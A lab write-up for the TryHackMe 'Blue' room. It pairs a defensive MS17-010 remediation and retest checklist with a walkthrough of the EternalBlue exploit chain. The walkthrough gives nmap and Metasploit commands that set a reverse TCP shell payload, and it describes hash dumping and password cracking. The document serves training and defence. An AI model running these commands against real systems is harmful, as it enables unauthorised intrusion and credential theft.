# Blue

[Easy rooms](../) · [Evidence review](#evidence-review) · [Assessment](#assessment) · [Retest](#retest)

**Does the Windows inventory establish exposure to MS17-010?**

## Evidence review

1. Identify Windows edition, build and installed servicing revision from the exercise inventory. A visible SMB service alone cannot establish vulnerability or patch status.
2. Compare the build with the managed update history, including superseding cumulative updates. Check the effective SMB protocol configuration and pending restart state independently.

## Verifying remediation on a legacy Windows host

> **Illustrative evidence** · An inventory lists SMB on a Windows machine associated with the Blue exercise.

1. Read the Windows edition, build and installed update list from the supplied host inventory. A service label cannot identify an installed fix.
2. Match that build to the organisation’s MS17-010 remediation record. Account for superseding cumulative updates when the original update number is absent.
3. Check the effective SMB settings and required restart status. Compare legacy dependencies with the migration plan before retiring older protocols.

**Interpretation** — The evidence should state patch status and protocol status separately. An active SMB listener is compatible with a patched machine.

## Assessment

> **Potential impact** · An unsupported SMB configuration can expose shared business resources, while version-only conclusions may misdirect remediation.

| Report field | Assessment |
| --- | --- |
| Evidence status | Illustrative assessment. A confirmed finding requires the corresponding room evidence. |
| Recommended change | Apply the supported update baseline, retire unnecessary legacy protocol support and restrict access to required clients. |

## Retest

Confirm installed and running build after maintenance. Verify required file sharing still works and obsolete versions are disabled.

<details>
<summary><strong>Room notes and original walkthrough</strong></summary>

## Room summary

This completed Windows target demonstrates how an exposed, unpatched SMB service can lead to remote access through MS17-010 (EternalBlue), followed by privilege escalation, credential recovery, and host-file investigation. The room is a full exploit chain: recon → exploit selection → session handling → credential cracking → evidence collection.

## Environment and tools

- TryHackMe AttackBox or a VPN-connected Linux VM
- Nmap for port and service discovery
- Metasploit Framework for the lab exploit and session management
- Meterpreter / Windows shell for post-exploitation checks
- John the Ripper for the captured password hash

## Walkthrough

### 1. Enumerate the target

Start the target and use its assigned address throughout. Run a full TCP service scan, recording versions and scripts' relevant output:

```bash
nmap -sC -sV -p- -oN blue-nmap.txt MACHINE_IP
```

The important lead is SMB on port 445. Check the service evidence for the MS17-010 vulnerability and use the room hints to confirm the target is the intended vulnerable host before attempting exploitation.

### 2. Gain a foothold with Metasploit

Start `msfconsole`, search for the MS17-010 EternalBlue module, then inspect its information and required options. Set the target address and choose the reverse TCP shell payload used by the room:

```text
use exploit/windows/smb/ms17_010_eternalblue
show options
set RHOSTS MACHINE_IP
set payload windows/x64/shell/reverse_tcp
run
```

If the first attempt does not open a session, verify the target address and module options, background any existing shell, and retry as directed by the lab. Confirm that a shell is actually available before moving on.

### 3. Escalate and manage the session

Background the initial shell when Metasploit requires it, then use the room's escalation task to obtain an elevated Meterpreter session. Verify the session and privilege level rather than assuming exploit output means escalation succeeded. Keep track of session IDs when multiple sessions are open.

### 4. Recover and crack the local password hash

From the elevated session, use the room's hash-dumping step to collect local account hashes. Identify the non-default account, save its hash in a local file, and use John against the supplied wordlist. Review the recovered result with John's show function; retain only the evidence required by the room.

### 5. Locate the three host markers

Inspect the Windows system root, the location associated with stored Windows password material, and the Administrators' profile. Treat each marker as evidence of the stage reached, not as a conventional flag format.

## Findings and defensive lessons

The attack depended on an obsolete, vulnerable SMB implementation being reachable. Patch MS17-010, disable SMBv1 where possible, restrict SMB to trusted network segments, monitor unusual SMB exploit traffic, and use unique strong local credentials. Hash dumping is a post-exploitation consequence of excessive privilege; credential protections and least privilege limit the impact.

## Evidence to retain

Nmap output, module and option selection, proof of the established and elevated sessions, the hash-cracking result, and the locations of the three markers. Do not store recovered credentials in public notes.

</details>

[Back to Easy rooms](../)

---

<div align="center">

**Author / Gresa Hisa**

</div>
